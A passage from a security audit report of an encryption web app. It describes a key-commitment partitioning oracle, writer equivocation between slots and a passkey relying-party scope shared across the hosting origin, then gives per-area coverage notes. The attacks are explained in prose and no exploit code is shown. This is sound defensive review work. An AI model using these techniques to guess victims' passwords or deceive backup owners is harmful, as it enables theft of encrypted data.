Partly recorded. docs/reports/REVIEW-2026-10-22.md:566 raises the custom-domain question and cites the shared-github.io cache-poisoning risk from PR #267 (also item 16 at line 281 and line 445). public/sw.js:11-17 and 173-183 record the shared origin as KM-R06. The origin-wide reach of 'self' and the SKIP_WAITING scope-check bypass via a framed or opened Keymaker document are not recorded.

### S-72

**No key commitment in the slot wrap or payload AEADs, and the design documents do not discuss it**

- Kind. vulnerability
- Severity. info
- Status. Partly recorded
- Location. `src/lib/keym-v2.ts:1444`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

AES-256-GCM and ChaCha20-Poly1305 are not key-committing, and the format adds no commitment: the slot wrap is SEAL(slot_key, const nonce, master_key, aad) (wrapMasterKey :1278) and candidates are accepted when the tag verifies and chunk 0 opens (unwrapCandidates :1444, openKeym2Stream :2939-2968). The read side also accepts PBKDF2 with 1 iteration (validateKdfParams decrypt mode), so a crafted container can make each trial cheap. Two consequences, both bounded:

(a) Partitioning oracle. An attacker who can get a victim to try their real password on attacker-supplied containers and observe open/fail can test several password guesses per attempt. For GCM the wrapped blob is 2 ciphertext blocks + tag, which allows a ciphertext valid under at most 3 chosen keys per slot; with 8 slots that is about 24 guesses per victim attempt (chunk 0, up to 1 MiB, can be made to verify under all 24 resulting master keys). This is a ~24x speed-up of an online, victim-in-the-loop guessing attack, not an offline break; the small fixed wrap size is what keeps it bounded.

(b) Equivocation by the writer. Someone who creates a container can give slot A and slot B different master keys and a chunk that opens under both to different plaintexts, so the owner's password and the heir's shares 'open the same backup' to different contents. In v3/v4 at most one of the two views has slotTableAuthentic = true; in v2 nothing distinguishes them.

Neither is exploitable against a backup the owner created and stores themselves. The gap is that FORMAT-V2/V3 and SECURITY.md are silent on commitment while describing multi-slot trial decryption in detail.

**How it plays out**

(a) Attacker sends 'is this your old backup?' files crafted from a dictionary; each time the victim reports whether it opened, about 24 candidate passwords are eliminated or one is confirmed. (b) A malicious preparer of an inheritance backup shows the owner one plaintext under the password while the share set opens another.

**Suggested fix**

Record the property and its bound in FORMAT-V2 section 8 / SECURITY.md. If a future format version is cut, add a commitment (e.g. store HKDF(master_key, 'keymaker.vN.commit') in the header and have each slot's reader compare it after unwrap, or derive the wrap key and a 32-byte check value from the slot key). Consider having the app warn before running a password against a slot whose declared KDF cost is far below the write floor.

**Prior record**

Partially: docs/AUDIT-BRIEF.md:118-119 (section 6, question 2) lists key commitment as an open reviewer question, without analysis and only for cross-container slot reuse. Not recorded as a finding in the design documents or roadmap.

### S-73

**Passkey relying party is the whole hosting origin**

- Kind. vulnerability
- Severity. info
- Status. Recorded before, still open
- Location. `src/lib/webauthn-prf.ts:182`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

create() passes `rp: { name: RP_NAME }` with no id and get() passes no rpId, so the RP ID defaults to the page origin's effective domain (the full host, e.g. 404secnotfound.github.io; §4.7's text says 'registrable domain', which is only the same thing because github.io is a public suffix). The credential is therefore usable by every path on that origin, not just the /Keymaker-v2 base path, and the PRF salt is a public function of the container's slot_salt (derivePrfSalt, keym-v2.ts:895). Keymaker's own CSP (connect-src 'none') does not apply to other pages served from the same origin. Within Keymaker itself a hostile container can only choose the slot_salt (hence the HKDF-derived PRF salt), and the resulting output never leaves the page/worker and is erased, so I found no leak in the app's own flow.

**How it plays out**

Any other project page published under the same GitHub Pages account (or anything else ever served from the same host, including a compromised sibling repo) can call navigator.credentials.get with the PRF salt computed from a victim container's public slot_salt; one user-verified tap on a prompt that says the familiar site name yields the 32 bytes that unwrap the master key, and that page is free to exfiltrate. Conversely, moving Keymaker to another host silently removes the passkey path (documented in §4.7).

**Suggested fix**

Document the trust boundary explicitly (SECURITY.md / AUDIT-BRIEF row), correct §4.7's 'registrable domain' wording to 'the origin's host', and consider serving Keymaker from a dedicated host with nothing else on it so the RP ID is not shared.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:589 ("considered and not reported": hosted trust boundary is the whole GitHub Pages origin, src/lib/webauthn-prf.ts:182); REVIEW-2026-10-22.md:176 (item 6: AUDIT-BRIEF has no row for the passkey slot's shared-origin exposure, filed P2); REVIEW-2026-10-22.md:621 (security residual: "the passkey slot inherits the whole GitHub Pages origin as its RP ID and no document says so"). docs/FORMAT-V2-DESIGN.md:1090-1094 covers the origin binding but not the shared-path exposure.

## 5. Coverage notes from each finder

### v2-header-kdf

Area v2-header-kdf. One finding, and it is an already-recorded open item; nothing new was found in the pre-authentication path.

Read in full:
- src/lib/keym-v2.ts lines 60-1570 (constants, version dispatch, core header and slot parsing, slot-table MAC, KDF input and derivation, chunk geometry, the slot walk), 1596-1770 (byte sources, container length), 1783-2240 (writers, for the reader/writer round-trip checks), 2420-2740 (sharesNeedPassword, slot enrolment, passkey and Shamir salt readers) and 2742-3428 (decryptKeym2, openKeym2Stream including the v4 padded-stream checks, armor, keym2UnlockCost, inspectKeym2, isKeym2Binary).
- src/lib/keymaker-crypto.ts: KDF_LIMITS, validateKdfParams, describeWeakKdf, loadHashWasm, validateCommon, validateStreamCommon, the size ceilings, detectFormat, the v2/v3/v4 branch of decryptData, openContainerStream.
- reference/keym2.py: parse_core_header, parse_container, parse_slot, the bound constants, _stretch, unwrap_master_key_from_slot, _chunk_layout, padded_len, unpad_stream, slot_secret_for, recover_master_key, decrypt_report.
- docs/FORMAT-V2-DESIGN.md sections 3, 3.1-3.3, 4.4, 6 and 6.1.
- The unlock-cost call site in src/components/encryptor/use-encryptor-state.ts (lines 2860-2935).

Checked and found sound:
- Every length and offset is bounded by format constants before any KDF runs or anything is allocated; slot_count is 1..8 and the largest head (953 bytes) fits the 1024-byte peek.
- The TypeScript bounds match the Python reference and section 6 exactly, including the read/write asymmetry and the slot-type/KDF pairing.
- Reserved bytes and flags are rejected per slot (slot skipped) or per container, as section 3.3 and 4.4 specify.
- The version byte and container_id are inside both AADs, so a v2/v3/v4 relabel fails authentication; detectFormat and the parser agree on versions 2, 3 and 4.
- The v4 length prefix is compared as a BigInt before it is narrowed, and the padded length and zero padding are verified.
- The Argon2id memory < 8 x parallelism case is skipped per slot in both implementations.
- The chunk layout is computed before any KDF, and the final-chunk flag is enforced through the nonce.

Considered and not reported:
- Eight maximum-cost passphrase slots (about 41 s Argon2id, 315 s PBKDF2 before authentication) is documented and accepted in section 6.1 and disclosed to the user by keym2UnlockCost.
- v2 slot-table stripping is the documented reason v3 exists.
- A trailing empty final chunk is accepted by both readers but can only be produced by someone holding the key.
- The key-file flag bit is accepted and ignored on HKDF slots; it is inside the slot AAD and has no effect.
- The pairing table in section 6 has no row for passkey slots (0x01 to HKDF). Section 4.7 states the rule and both implementations enforce it, so this is a documentation gap only.

Not run: node_modules is not installed in this container (no hash-wasm) and the Python argon2 package is absent, so no proof of concept or test suite was executed. The finding is traced statically. I did not review the Shamir share decoding, the armor and paper paths beyond dearmorKeym2, the self-extracting page or the UI, which belong to other areas.

### v2-aead-stream

Area: v2-aead-stream. No critical, high or medium issue found; one low finding, traced by reading only (not reproduced).

Read in full:
- src/lib/keym-v2.ts: constants and header geometry (60-210), core header / head parsing (340-600), key expansion, nonceFor, padded length, chunkCount / chunkLayout / chunkGeometry, seal / open (1020-1290), unwrapMasterKey / opensFirstChunk, sources and sinks, containerCollector, every encrypt*ToSink entry down to writeKeym2SlotsToSink (1523-2130), decryptKeym2 and openKeym2Stream / drain / discard (2740-3090).
- docs/FORMAT-V2-DESIGN.md section 5 (5.1-5.5).
- reference/keym2.py payload code: nonce_for, _chunk_layout, _split_plaintext, padded_len, pad_stream / unpad_stream, _seal / _open, _seal_stream, _opens_first_chunk, decrypt_report.
- Stream consumers, for the section 5.5 commit rule: src/lib/crypto-worker.ts (380-760), src/lib/crypto-client.ts (stream encrypt, verify, open, drain), src/lib/save-target.ts, src/lib/keymaker-crypto.ts (encryptContainerToSink, openContainerStream, decryptData error mapping), and the streamed-decrypt save handler in src/components/encryptor/use-encryptor-state.ts (3385-3495).

Checked and found sound:
- Nonce is an 88-bit counter plus flag byte, exact below 2^48 chunks; the master key is fresh CSPRNG on every app write path, and `explicit` keys are reachable only from conformance harnesses.
- The final flag is enforced by construction in the TypeScript reader, the Python reader and the self-extract page. Truncation on a chunk boundary, truncation to chunk 0 only, reordering and extension all fail authentication or the length geometry.
- Empty payload is one zero-length chunk; an exact multiple of 1 MiB is written without a trailing empty chunk, and both readers accept either encoding identically.
- AAD is the contiguous core header (8 bytes in v2, 24 including container_id in v3/v4) for every chunk and layer; reserved flag bits are rejected.
- v4 steps 1-4 run on chunk 0 before anything is emitted, with the 64-bit prefix compared as a BigInt before narrowing; the zero-padding check runs per chunk before emit and matches Python's result.
- Section 5.5: the in-memory decrypt erases its buffer on any failure; the streamed decrypt writes to a createWritable temporary and commits only after the worker's final drain answer, which waits for every ack and checks the byte count and session identity; abort runs on every other path.
- The streaming writer length-checks every read and erases chunk buffers in finally.
- The 1024-byte head peek covers the largest head (953 bytes).

Not done:
- `npm run test:keym2-stream` could not run in this container (ERR_MODULE_NOT_FOUND, dependencies not installed), and I did not install anything, so no PoC was executed.
- The self-extract page's chunk loop was only grepped, not read in full.
- Slot wrap, Shamir, passkey, armor and paper code are outside this area and were read only where the payload path calls into them.
- What Chromium's save dialog does to an existing chosen file before close() is recorded as unobserved in save-target.ts; I did not test it.

### v2-slots

Read in full: src/lib/keym-v2.ts lines 60-1570 and 1700-3120 (constants, header/slot parsing, slot-table MAC, all key derivation and HKDF labels, wrap/unwrap, the candidate walk, every writer, both enrolment functions, decrypt/openKeym2Stream) and 3225-3428 (unlock cost, inspect). Skimmed only: 1580-1700 (byte sources) and the armor section, which belong to other areas. In reference/keym2.py read the matching parts: parse_core_header/parse_container/parse_slot, KDF-input builders, derive/wrap/unwrap, verify_slot_table, assemble, slot_secret_for, recover_master_key, decrypt_report, all of section F (add_slot, add_shamir_slot, add_both_slot, add_passkey_slot, remove_slot, rewrap_slot), build_passkey_slot, and the CLI's add-passkey/decrypt secret handling. Read FORMAT-V2-DESIGN 4.3-4.5 and 6, FORMAT-V3-DESIGN 5-7. Followed callers into src/lib/keymaker-crypto.ts (KDF_LIMITS, validateKdfParams, key-file passing, writer dispatch, describeOpenedSlot) and src/components/encryptor/use-encryptor-state.ts (passkey enrol and unlock, slot-table warning).

Checked and found sound (no finding): slot AAD binds core header + full prefix, so type, KDF id, params, flags and salt cannot be altered; v3/v4 bind container_id, so foreign slots do not unwrap; v3-to-v2 downgrade fails on the AAD; the v3 MAC covers header, count and whole records and is verified per candidate; v2 spliced-slot handling confirms candidates on chunk 0 in both readers and both enrolment paths; type/KDF pairing is enforced before any KDF; KDF limits fit the wire field widths; domain strings are distinct for all four slot types and K_table; the app draws a fresh master key, salts, container id and passkey slot salt per encryption (no wrap-nonce reuse path found); empty-vs-absent key file is treated the same on write and read in both languages; TS and Python agree on parse bounds and skip rules; weak-KDF reporting uses the slot that opened; the app never passes explicit secrets. v2 slot stripping is undetectable by design, is recorded (FORMAT-V3 section 7) and the UI says so on open, so it is not listed.

Ran: one scratch PoC against reference/keym2.py at <scratchpad>/v2-slots/poc.py, PBKDF2 only, with the absent argon2 module stubbed (so no Argon2 path was executed). It reproduced findings 2, 3 and 4 on the reference; the TypeScript side of each is traced from code, not executed. Findings 1 and 5 are traced only. No test suites were run. Not covered: the Shamir module internals, the self-extracting page's reader, paper parts and armor.

### v3-v4

Area: KEYM v3/v4 specifics. One finding (medium, reproduced); everything else I traced held up.

Read in full: docs/FORMAT-V3-DESIGN.md, docs/FORMAT-V4-DESIGN.md, src/lib/seal-verdict.ts (this is the CSP "sealed" verdict and has nothing to do with slot_table_mac; the MAC verdict travels as slotTableAuthentic / slotTable instead).

Read the v3/v4-relevant parts of:
- src/lib/keym-v2.ts: header and slot parsing, slot-table MAC compute/verify/require, padded_len, chunk geometry, unwrapCandidates/unwrapMasterKey, writeKeym2SlotsToSink, addShamirSlotKeym2/addPasskeySlotKeym2, decryptKeym2, openKeym2Stream including drain, inspect/unlock-cost helpers.
- reference/keym2.py: parse_core_header/parse_container, MAC functions, padded_len/pad_stream/unpad_stream, recover_master_key, decrypt_report/decrypt, all add_*/remove_slot/rewrap_slot, assemble, _inspect, CLI encrypt/decrypt branch.
- src/lib/keymaker-crypto.ts: detectFormat, decryptData, openContainerStream, the v4 size ceilings.
- The slotTable mapping in src/lib/crypto-worker.ts and src/lib/crypto-client.ts; the UI surfacing in use-encryptor-state.ts, secret-form.tsx, audio-stego-tool.tsx, container-inspector.tsx; the embedded reader in keym-v2-selfextract.ts.
- scripts/keym2-dispatch.mts: header and imports only. It is a test script, not runtime dispatch.

Ran (Python reference only, from <scratchpad>/v3-v4/, with argon2-cffi installed into a scratch directory):
- poc_rollback.py: reproduces the finding below on v3 and v4.
- poc2.py: non-conforming v4 streams (empty, 7 bytes, L = 2^63, wrong bucket, non-zero padding) all give the generic rejection; relabelling v4 as v3 or v2 is rejected.

Checked and found sound:
- Downgrade: the version byte is in both AADs and in the MAC message, so v4→v3→v2 relabelling fails. detectFormat routes 2/3/4 correctly and unknown versions do not fall through to the legacy PBKDF2 path.
- v4 padding: steps 1-4 run on chunk 0 after AEAD and before any byte is emitted; step 5 runs per chunk; all rejections are generic and reachable only by a key holder, so there is no padding oracle. The BigInt bound precedes the narrowing to a number. Size ceilings match padded_len at 100 MiB and 1 GiB.
- Residual size leak matches v4 §5. The UI refuses to turn a v4 container into a self-extracting page, so no unpadded twin is written.
- MAC surfacing: every reader path (in-memory decrypt, verify, streamed verify, two-phase open/drain, no-worker fallback, audio tool, self-extracting page, Python CLI and library) carries the verdict to a visible warning. Every writer path refuses on `false`.
- container_id is CSPRNG in all three writers and is not used as a trust anchor anywhere.

Not done:
- No TypeScript was executed (node_modules is absent), so the TS side of the finding is by code reading; the construction is the same as the Python I ran.
- The npm suites and Playwright were not run.
- Paper/QR parts, Shamir internals, WebAuthn and the v1/legacy paths were not reviewed beyond where v3/v4 code calls into them.

### shamir

Read in full: src/lib/keym-v2-shamir.ts (all 670 lines), src/components/encryptor/shares-dialog.tsx, the share/0x02/0x03 code in src/lib/keym-v2.ts (slot-secret builders ~796-975, slotSecretFor/unwrapCandidates/unwrapMasterKey 1290-1566, encryptKeym2WithSharesRequired*/encryptKeym2WithSlots*/sharesNeedPasswordKeym2/addShamirSlotKeym2/shamirSlotSaltsKeym2 2120-2640), reference/keym2.py §D2 (gf_mul..is_share_text 1312-1780), shares_need_password/slot_secret_for/recover_master_key (2337-2483) and the add-shares CLI branch, src/lib/access-policy.ts, src/lib/keym-text.ts, the share parts of src/lib/printout-check.ts, src/components/encryptor/shared.ts (share-line parsing/bounds/set codes), the Shamir controls in secret-form.tsx, the rehearsal and share plumbing in use-encryptor-state.ts, and the encrypt branches of crypto-worker.ts / crypto-client.ts. Grepped SECURITY-AUDIT.md, docs/reports/*, docs/ROADMAP.md, docs/AUDIT-BRIEF.md and FORMAT-V2-DESIGN.md §4.6/§4.8/§6 for each candidate.

Ran (bun, PoCs in <scratchpad>/shamir/): exhaustive gfMul against a reference multiply (0 of 65536 mismatches), gfInv for all 255 non-zero elements, split/combine round-trip for every k,n in 2..16 with random k-subsets and a k-1 negative, v1/v2 text round-trips with case/whitespace/BOM variants, mixed v1+v2 rejection, the printout check against a 0x03 container (finding 1), and the forged low-index strip (finding 3).

Checked and found sound (no finding): GF(256) arithmetic and inversion; coefficients drawn as one (k-1)*32 CSPRNG block and erased; x=0, x>255, non-integer and duplicate indices are refused in both shamirCombine and parseShare; k/n bounds in the library; base32 padding-bit and length checks; set-id comparison over the share's full width against the slot salt in both languages; a forged or foreign share can only cause failure, never wrong-secret acceptance, because the slot AEAD unwrap and the chunk-0 check sit behind it; mask-based constant-time multiply with no table lookups; erasure of decoded values, records and share secrets on all exits I traced; rehearsal passes an empty password for shares-alone sets so it does test the heir's path; 0x03 writer refuses a passkey beside it and the reader refuses HKDF for 0x03.

Not done: node_modules is absent in this container, so no npm test suites, no build and no Playwright run; finding 2 is therefore traced from source only, not reproduced in a browser. I did not review paper-vault.tsx strip rendering, container-inspector.tsx beyond a grep, or the self-extracting page (it does not combine shares).

### v1-legacy

Read in full: src/lib/keymaker-crypto.ts (all 2006 lines), src/lib/crypto.ts (all), reference/keym.py (all), src/lib/keym-text.ts. Followed calls into src/components/encryptor/shared.ts (base64ToUint8Array, containerFromTextFile), the decrypt handler and error mapping in src/components/encryptor/use-encryptor-state.ts (approx. lines 2793-2900, 3290-3330), the error boundary in src/lib/crypto-worker.ts (835-870), and the slot-walk KDF error handling in src/lib/keym-v2.ts (1452-1485) for comparison. Grepped SECURITY-AUDIT.md, docs/ROADMAP.md, REVIEW-2026-10-22, REVIEW-2026-11-10 and PQC-AUDIT-2026-12-03 for each candidate.

Ran: one PoC at <scratchpad>/v1-legacy/poc.py driving reference/keym.py's CLI against text-form variants of a v1 container (argon2-cffi is not installed in this container, so it was stubbed and only the PBKDF2 path was exercised). No browser tests or npm suites were run; the TypeScript findings are code traces, not reproductions.

Checked and found sound (no finding): KDF ceilings are applied in parseKeym / keym.py parse() before any derivation and agree between the two languages (PBKDF2 10M; Argon2id t<=10, 256 MiB, p<=8); header length is established before any field read in both; the full settings block including magic, version, flags and nonces is AAD for every AEAD layer in both; a v1 PBKDF2/AES container cannot be re-framed as headerless v0 because v0 uses no AAD and the tag fails; detectFormat routes unknown KEYM versions and short KEYM prefixes to the parser instead of the v0 PBKDF2 path; decrypt-side size ceiling is enforced in the core; key-file buffers are erased on every exit including the multi-candidate legacy path; HKDF subkey derivation matches (zero salt vs salt=None); keym.py _open_private checks. The UI guards crypto.subtle at startup, so the untyped 'Web Crypto API not available' in decryptData is not reachable in practice.

Not covered: KEYM v2/v3/v4 internals (keym-v2.ts, keym2.py) beyond the dispatch boundary, crypto-client.ts fallback logic, self-extract page, paper/QR paths. Legacy IttyBitz (IBTZ v0/v1) has no offline reference reader in reference/; only the web app opens it. That is a recovery-kit gap, not a code defect, and is noted here only.

All findings below are low severity: each is a legitimate backup being refused or misdiagnosed as a wrong password, with a workaround. I found no path in this area to disclosure, forgery, downgrade or undetected tampering. Three of the five are already recorded in earlier reviews and are still open in the current tree.

### worker

Read in full: src/lib/crypto-worker.ts (902 lines), src/lib/crypto-client.ts (1030), src/lib/worker-probe-policy.ts, scripts/build-crypto-worker.mjs. Followed calls into src/lib/keymaker-crypto.ts (secureErase, validateCommon/validateStreamCommon, encryptContainer, encryptContainerWithSharesRequired, encryptContainerWithSlots, encryptContainerToSink, decryptData, openContainerStream, guardSink), src/lib/keym-v2.ts (stream writer head/sink use, openKeym2Stream drain/discard), and the callers in src/components/encryptor/use-encryptor-state.ts (encrypt, decrypt, verify, streamed open/drain, Stop, lock, input-type switch, calibration). Grepped SECURITY-AUDIT.md, docs/reports/*.md and docs/ROADMAP.md for worker items.

Nothing was executed: no PoC, no test suite. Everything below is from reading and tracing.

Checked and found sound (no finding):
- Request ids: one monotonic counter, acks take their own ids, chunk messages are routed by stream id and erased when no stream is registered.
- Stale results after cancel: every cancel path (Stop, abortStream, worker error, probe timeout) terminates the worker, and terminate() empties the outside port queue, so no late response can arrive.
- Session protocol for streamed decrypt: sessionEpoch/postEpoch/openedIn agree on every interleaving I traced (second open during derivation, any non-drain request during a drain, drain with no session, double drain, the ping only ever reaching a fresh worker). A drain overtaken by another request fails rather than reporting success; the final drain answer is sent only after all chunks are acked and counted.bytes equals plaintextBytes.
- Flow control: single-waiter wake is safe because the core awaits each sink.write; no lost wakeup found.
- Transfer vs copy: sinks copy views that do not span their buffer; the encrypt-stream head is the writer's own copy, not the transferred buffer.
- Error text: the worker forwards only KeymakerError messages; no console logging in the worker, client or crypto core.
- Zeroization: the PRF output is erased on both sides on every exit; the core erases the key file on every exit; the page hook's finally erases inputBuffer/keyFileBuffer when the client rejects before transfer (e.g. Stop during the probe).
- Slot policy: the §4.8 passkey + password-and-shares refusal is enforced in the worker's in-memory branch, in encryptContainerToSink for the streamed branch, and in the no-worker fallback.
- Build script: fails closed on a missing listener or residual import syntax.

Seen but not reported, because the shipped client cannot reach them: (a) the worker's in-memory `encrypt` §4.8 refusal and unknown-op paths throw before the core, so a transferred key file is not erased there (the streaming ops have a backstop, the in-memory ops do not); the UI never sends that combination. (b) post() leaves a pending entry and clears openedIn if postMessage throws synchronously; I found no input from the shipped UI that makes it throw.

Already recorded and not re-reported: mixed build (new page with an old cached crypto-worker.js) in docs/reports/REVIEW-2026-11-10.md.

Not covered: no browser run of the worker, Stop or streaming specs; hash-wasm's behaviour under two concurrent Argon2id calls in one worker (calibration alongside an operation) was not examined; public/sw.js caching of the worker script only skimmed.

The one finding sits in use-encryptor-state.ts, outside the four assigned files; it is included because it is the page-side half of "a cancelled operation still delivers part of its result".

### text-paper-qr

Read in full: src/lib/keym-text.ts, src/lib/keym-v2-paper.ts, src/lib/qr-decode.ts, src/lib/printout-check.ts, src/lib/camera-progress.ts, src/components/camera-scan.tsx, src/components/paper-vault.tsx. Followed calls into src/components/encryptor/use-encryptor-state.ts (handleTextSecretChange, handleQrImageFiles, checkPrintout, printPaperVault, paper-vault state/print effect), src/components/encryptor/shared.ts (preparePaperParts, containerFromTextFile, isShareText/mergeScannedShares), src/components/encryptor/shares-dialog.tsx (print handler), src/lib/backup-workflow.ts (mergePrintoutCoverage), src/lib/keym-v2-shamir.ts (shareTextSetCode), the print CSS in src/app/globals.css, FORMAT-V2-DESIGN §7.3, and the Python counterparts in reference/keym2.py (IGNORABLE, text_lines, decode_parts, decode_parts_v2, paper_capacity*).

Checked and found sound (no finding): the IGNORABLE set in keym-text.ts matches keym2.py code point for code point (dumped the literal); PART_RE/PART2_RE are anchored, ASCII-only and identical in both languages; KMPART2 reassembly rejects duplicate, out-of-range, zero-total, mixed-cid/total/length, missing and truncated sets, and the 128-bit fingerprint over the reassembled bytes means a mistyped or hostile part cannot yield a wrong container silently; non-canonical base64 tail bits are accepted by both readers but are bound by the fingerprint (v2) or the AEAD (v1); KMPART1's lack of checksum/identity is documented and by design (AEAD is the backstop). 997-byte symbol sizing arithmetic (702 bytes/part, 995-char line) is correct. QR decode loops are all bounded (32 codes per image, tile count bounded by MIN_TILE_EDGE, retry edges capped at 4000 px); jsqr exceptions are caught by callers. Camera cleanup stops tracks and clears the scratch canvas and code list.

Not run: no node_modules in the container, so nothing was executed (no jsqr/Playwright PoC); all findings are from static tracing and say so. Did not review jsqr or qrcode.react internals, the main-thread cost of jsqr on large photos (already noted as item 24 in REVIEW-2026-10-22), or decompression-bomb behaviour of createImageBitmap (browser-level, self-supplied file).

### selfextract

Read in full: src/lib/keym-v2-selfextract.ts (708 lines), src/components/self-extract-export.tsx, and the relevant parts of tests/browser/self-extract.spec.ts, src/lib/keym-v2.ts (core header / head / slot parsing, validateKdfParams bounds, buildKdfInput, expandKeys, chunkGeometry, verifySlotTable, candidate walk at ~2930-2972, armor/dearmor), reference/keym2.py (webcrypto_profile_violations, extract_selfextract, parse_container), reference/bridge.mts selfextract/profile subcommands, FORMAT-V2-DESIGN.md §7.2, and the call site in secret-form.tsx / use-encryptor-state.ts.

Ran (PoC under <scratchpad>/selfextract/, nothing in the repo touched): node_modules is absent so the bridge and the repo's Playwright suite could not run. Instead build.mjs evaluates DECRYPTOR_JS and the page template straight out of the TS source, wraps a hand-built v2 PBKDF2/AES container, and run.cjs drives it in the container's Chromium over file://. Results: (1) the pinned SELF_EXTRACT_SCRIPT_SHA256 equals the actual sha256 of DECRYPTOR_JS (sha256-nKRXybcr...4eI=), and the script is pure ASCII; (2) the page decrypts under its own CSP with zero console errors; (3) plaintext does NOT survive reload or back-navigation in the textarea (#out empty, save href back to '#') and the marker string was not found anywhere in the persistent Chromium profile after close - so the form-state/session-restore leak I suspected is not real in Chromium (not tested in Firefox/WebKit: binaries absent).

Checked and found sound (no finding):
- Injection: the only interpolations are the armor block (base64url + 'keym2:' + newlines, inside fixed sentinels), appVersion and createdOn (both escapeHtml'd, text context), the constant CSP and the constant script. No label/filename/container-derived text reaches the page. No '</script>', '<!--' or '${' inside DECRYPTOR_JS. Comment sentinels sit inside the <pre>, so textContent excludes them.
- CSP: default-src 'none', hash-pinned single script, connect-src/img-src/base-uri/form-action 'none'. Meta CSP cannot carry frame-ancestors; the script compensates by hiding the document when framed.
- Decryptor vs src/lib/keym-v2.ts, field by field: magic/version (v2, v3 only; v4 refused and the writer refuses v4), cipher 0 only, reserved header bytes, slot count 1..8, min length payloadOffset+16, slot type/kdf/flag/reserved-byte checks identical to parseKeym2Slot (mask 0xFE, bytes 3..7, 44..47), PBKDF2 iterations 1..10,000,000 identical to validateKdfParams('decrypt'), KDF input LP(ctx)||LP(NFC(pw))||LP(''), slot AAD core||prefix48, wrap nonce 0..0FF, AES-only so keys are used directly exactly as expandKeys does, chunk geometry and final-flag nonce identical (truncation fails), v3 slot-table MAC message/HKDF info identical and warn-not-refuse like the app.
- Global-scope traps: every global is suffixed or non-colliding (no status/name/top/length/open/etc.).
- Stale 'Saved' label across backups: not reachable, outputText is cleared at the start of each run which unmounts the component.

Divergences that exist but I did not rate as findings: the page's dearmor ignores the full §7 IGNORABLE set at the ends of the <pre> text, whereas extractSelfExtract (TS) and extract_selfextract (Python) strip ASCII whitespace only, as §7.2 specifies - so a NBSP/BOM directly adjacent to a sentinel opens in the page and is refused by the two external extractors; the page is the more lenient reader so no backup is lost through it. The page copy also hard-codes an https://github.com/... link as the fallback tool location, which has no integrity binding (inherent). Not covered: Firefox/WebKit behaviour, the 'Saved' wording item (already filed as October 3.10), and the shared triggerDownload immediate-revoke pattern (belongs to the area owning shared.ts).

### audio-stego

Read in full: src/lib/audio-stego.ts (355 lines), src/components/audio-stego-tool.tsx (708 lines), docs/FORMAT-AUDIO-STEGO.md (245 lines). Grepped SECURITY-AUDIT.md, docs/ROADMAP.md and docs/reports/* for audio/stego/WAV/resample/decode-bound mentions. Glanced at encryptViaWorker in src/lib/crypto-client.ts and the test titles in tests/browser/audio-stego.spec.ts and audio-secret-state.spec.ts.

Ran one library-level PoC (esbuild bundle of audio-stego.ts under <scratchpad>/audio-stego/poc.mts): hostile fmt fields flow into the written carrier; a trailing empty `data` chunk makes a valid carrier unreadable. The second is spec-conformant ("the later one is used") and needs write access to the file, so it is not reported.

Checked and found sound:
- RIFF chunk walk: sizes are JS doubles so no integer overflow; odd padding handled; truncated fmt and EXTENSIBLE fmt refused as AudioStegoError; data length clipped to the file; no raw RangeError path found in the sample loop (sampleCount is floored).
- Capacity math: `floor(n/8) - 10 >= len` is exactly `n >= 8*(len+10)`.
- extractContainer bounds payloadLen against the sample count before allocating; rejects zero length, bad version and bad depth.
- A random file passing the 48-bit magic/version/depth check is negligible, and the payload still goes through the container's own validation.
- The generation guard covers wipe, sub-mode switch and carrier swap for both runHide and runReveal.
- The WAV path is naturally bounded at about 100M samples by the 100 MB file cap.

Not done: no browser run, so the component findings (race, Web Audio resampling, decode allocation) are traced from code, not reproduced. I did not audit the reference/keym2.py audio reader or TS/Python parity; the 2026-11-10 review records 76 crafted WAVs agreeing.

Minor doc inconsistency not filed as a finding: FORMAT-AUDIO-STEGO.md lines 96-97 say embedding refuses when `container.length + 10` exceeds `floor(n/8) - 10`, which subtracts the header twice. The code (audio-stego.ts:43-46, 67-68) subtracts it once and is correct.

### passkey

Read in full: src/lib/webauthn-prf.ts, src/lib/access-policy.ts, docs/FORMAT-V2-DESIGN.md §4.7 (lines 1010-1200). Read the passkey-relevant parts of src/lib/keym-v2.ts (slot parsing 534-669, derivePrfSalt/buildPasskeyInput 884-919, slotSecretFor/unwrapCandidates/unwrapMasterKey 1298-1545, encryptKeym2WithSlotsToSink 2284-2418, passkeySlotSaltsKeym2/passkeyOnly/addPasskeySlotKeym2 2586-2739, openKeym2Stream 2871-2979), src/lib/crypto-worker.ts 590-901, src/lib/crypto-client.ts 395-492 and 700-779, src/lib/keymaker-crypto.ts 1772-1858, src/components/encryptor/use-encryptor-state.ts (processData: 2290-2420, 2480-2725, 2780-2960, 3030-3180, 3286-3362), src/lib/backup-workflow.ts 76-381, and grepped secret-form.tsx / recovery-tab.tsx / reference/keym2.py for passkey handling. Grepped SECURITY-AUDIT.md, both REVIEW reports, the PQC audit, ROADMAP and AUDIT-BRIEF for each candidate.

Checked and found sound (no finding): PRF salt = HKDF(slot_salt, info 'keymaker.v2.prf-salt') is domain-separated from the slot key and matches the spec; passkey_input is length-prefixed with its own context string; slot type/KDF pairing is enforced before any KDF; userVerification is 'required' on create and get; residentKey required; enrolment binds the second tap to the created rawId and verifies it; a 32-byte length check guards the PRF output at every layer; the PRF output is erased on page and worker on every exit and I found no path where it is erased before the slot is wrapped (so no all-zero-keyed slot); the worker and the no-worker fallback both refuse passkey + §4.8; passkey-only containers are refused by addPasskeySlotKeym2 and unreachable from the encrypt path; a 1 KiB stream head is enough for passkeySlotSaltsKeym2 (max head 953 + tag < 1024); a hostile container can only influence the PRF salt through HKDF of its slot_salt, and the resulting output never leaves the page/worker; wrong-passkey output just fails to unwrap; slot splicing gains nothing because the candidate must open chunk 0.

Not run: no browser or PoC was executed; all findings are from code tracing. Not verified: real-authenticator behaviour (the suite stubs/virtualises WebAuthn), in particular whether Safari's user-gesture rule lets the second ceremony of enrolment (get() immediately after create(), after several awaits) proceed; if it does not, enrolment fails closed with the orphan-passkey message. Did not review keym-v2-selfextract.ts beyond confirming it only notes and skips passkey slots.

### entropy

